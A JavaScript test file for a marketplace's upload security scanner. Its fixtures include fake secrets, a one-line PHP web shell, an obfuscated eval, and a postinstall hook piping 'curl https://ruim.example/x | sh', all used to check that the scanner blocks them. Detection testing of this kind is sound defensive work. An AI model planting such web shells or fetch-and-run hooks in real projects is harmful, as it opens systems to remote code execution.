import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import test from "node:test";
import { strToU8, zipSync } from "fflate";

const { advisoryFindings, headerFindings, isExposedFile, lockedPackages, readZip, scanFiles, verdictOf } = await import("../src/lib/security-scan/rules.ts");
const zip = (files) => zipSync(Object.fromEntries(Object.entries(files).map(([name, text]) => [name, typeof text === "string" ? strToU8(text) : text])));
const scan = (files) => { const read = readZip(zip(files)); const findings = [...read.findings, ...scanFiles(read.files)]; return { ...read, findings, verdict: verdictOf(findings, !read.error) }; };
const rules = (result) => result.findings.map(({ rule }) => rule);
// Montadas em partes para nenhum scanner confundir estes exemplos com chaves reais.
const stripe = ["sk", "live", "9fKq2LmZx7Rt4WvB8nYc3HdP"].join("_");
const jwt = (role) => ["eyJhbGciOiJIUzI1NiJ9", Buffer.from(JSON.stringify({ iss: "supabase", role })).toString("base64url"), "c2lnbmF0dXJlLXF1YWxxdWVyLTk4"].join(".");

test("site comum passa, inclusive com nomes que lembram segredo", () => {
  const result = scan({
    "site/index.html": "<!doctype html><script src='app.js'></script>",
    "site/app.js": `const password = document.querySelector("#password").value;\nconst pk = "pk_live_abc";\nconst anon = "${jwt("anon")}";`,
    "site/.env.example": `STRIPE_SECRET_KEY=${["sk", "live", "x".repeat(24)].join("_")}\nDATABASE_URL=postgres://user:password@localhost:5432/app`,
    "site/README.md": "Use DATABASE_URL=postgres://postgres:[YOUR-PASSWORD]@db.exemplo.com/postgres",
  });
  assert.deepEqual(result.findings, []);
  assert.equal(result.verdict, "passed");
});

test("segredos travam, com arquivo e linha, sem guardar o valor", () => {
  const result = scan({
    "site/a.js": `// oi\nconst k = "${stripe}";`,
    "site/b.js": `const s = "${jwt("service_role")}";`,
    "site/c.ts": "const url = 'postgres://app:Tr0ub4dor9@banco.minhaloja.com.br:5432/loja'",
    "site/.env": "NEXT_PUBLIC_URL=https://a.com\nJWT_SECRET=q8Zr2vLp0sWm",
  });
  assert.equal(result.verdict, "blocked");
  assert.deepEqual(rules(result).sort(), ["database-url", "env-file", "stripe", "supabase"]);
  assert.equal(result.findings.find(({ rule }) => rule === "stripe").where, "a.js:2");
  const saved = JSON.stringify(result.findings);
  for (const secret of [stripe, "Tr0ub4dor9", "q8Zr2vLp0sWm"]) assert.ok(!saved.includes(secret));
});

test("código malicioso e arquivo perigoso travam", () => {
  const result = scan({
    "x/index.js": "eval(atob('YWxlcnQoMSk='))",
    "x/shell.php": "<?php system($_GET['c']);",
    "x/setup.exe": new Uint8Array([77, 90, 0, 0]),
    "x/package.json": JSON.stringify({ scripts: { postinstall: "curl https://ruim.example/x | sh" } }),
    "../fora.js": "1",
  });
  assert.deepEqual(rules(result).sort(), ["executable", "hidden-code", "install-script", "unsafe-path", "web-shell"]);
  assert.equal(result.verdict, "blocked");
});

test("pacote ilegível nunca conta como aprovado", () => {
  const broken = readZip(new Uint8Array([1, 2, 3]));
  assert.ok(broken.error);
  assert.equal(verdictOf([], false), "incomplete");
  assert.ok(readZip(zip({})).error);
});

test("pacote que mente sobre o tamanho é recusado, não cortado", () => {
  const bytes = zip({ "a.js": `${"x".repeat(5000)}\neval(atob('YQ=='))` });
  const view = new DataView(bytes.buffer, bytes.byteOffset);
  for (let i = 0; i < bytes.length - 4; i++) if (view.getUint32(i, true) === 0x02014b50) view.setUint32(i + 24, 10, true);
  assert.ok(readZip(bytes).error);
});

test("node_modules e .git pedem atenção; arquivo grande fica anotado", () => {
  const result = scan({ "p/index.html": "oi", "p/node_modules/a/index.js": "eval(atob('x'))", "p/.git/HEAD": "ref: refs/heads/main", "p/big.js": "a".repeat(3 * 1024 * 1024) });
  assert.deepEqual(rules(result).sort(), ["git-folder", "node-modules"]);
  assert.equal(result.skipped, 1);
  assert.equal(result.verdict, "attention");
});

test("bibliotecas: só produção, e vulnerável pede atenção sem travar", () => {
  const lock = { packages: { "": {}, "node_modules/lodash": { version: "4.17.15" }, "node_modules/a/node_modules/@b/c": { version: "1.0.0" }, "node_modules/vitest": { version: "1.0.0", dev: true } } };
  const packages = lockedPackages([{ path: "package-lock.json", text: JSON.stringify(lock) }]);
  assert.deepEqual(packages, { lodash: ["4.17.15"], "@b/c": ["1.0.0"] });
  assert.equal(lockedPackages([{ path: "package.json", text: "{}" }]), null);
  assert.equal(lockedPackages([{ path: "index.html", text: "" }]), undefined);
  assert.equal(verdictOf(advisoryFindings({ lodash: [{ severity: "critical", title: "Prototype Pollution" }] }, packages), true), "attention");
  assert.equal(verdictOf(advisoryFindings({ lodash: [{ severity: "critical", title: "Malware in lodash" }] }, packages), true), "blocked");
});

test("demonstração: página inicial em qualquer endereço não é arquivo exposto", () => {
  assert.equal(isExposedFile("/.env", "<!doctype html><html></html>"), false);
  assert.equal(isExposedFile("/.env", "DB_PASSWORD=abc"), true);
  assert.equal(isExposedFile("/.git/HEAD", "ref: refs/heads/main\n"), true);
  assert.equal(headerFindings(new Headers())[0].severity, "info");
});

test("aprovação exige verificação e registra o motivo quando há problema", () => {
  const route = readFileSync(new URL("../src/app/api/admin/marketplace/templates/[id]/route.ts", import.meta.url), "utf8");
  assert.ok(route.indexOf("from(SCAN_TABLE)") < route.indexOf(".update({ status: body.status })"));
  assert.match(route, /scan\.file_fingerprint !== await deliveryFingerprint/);
  assert.match(route, /overridden_by: auth\.userId/);
  const sql = readFileSync(new URL("../supabase/migrations/20261231000000_template_security_scans.sql", import.meta.url), "utf8");
  assert.match(sql, /enable row level security/);
  assert.match(sql, /revoke all on table public\.template_security_scans from anon, authenticated/);
});
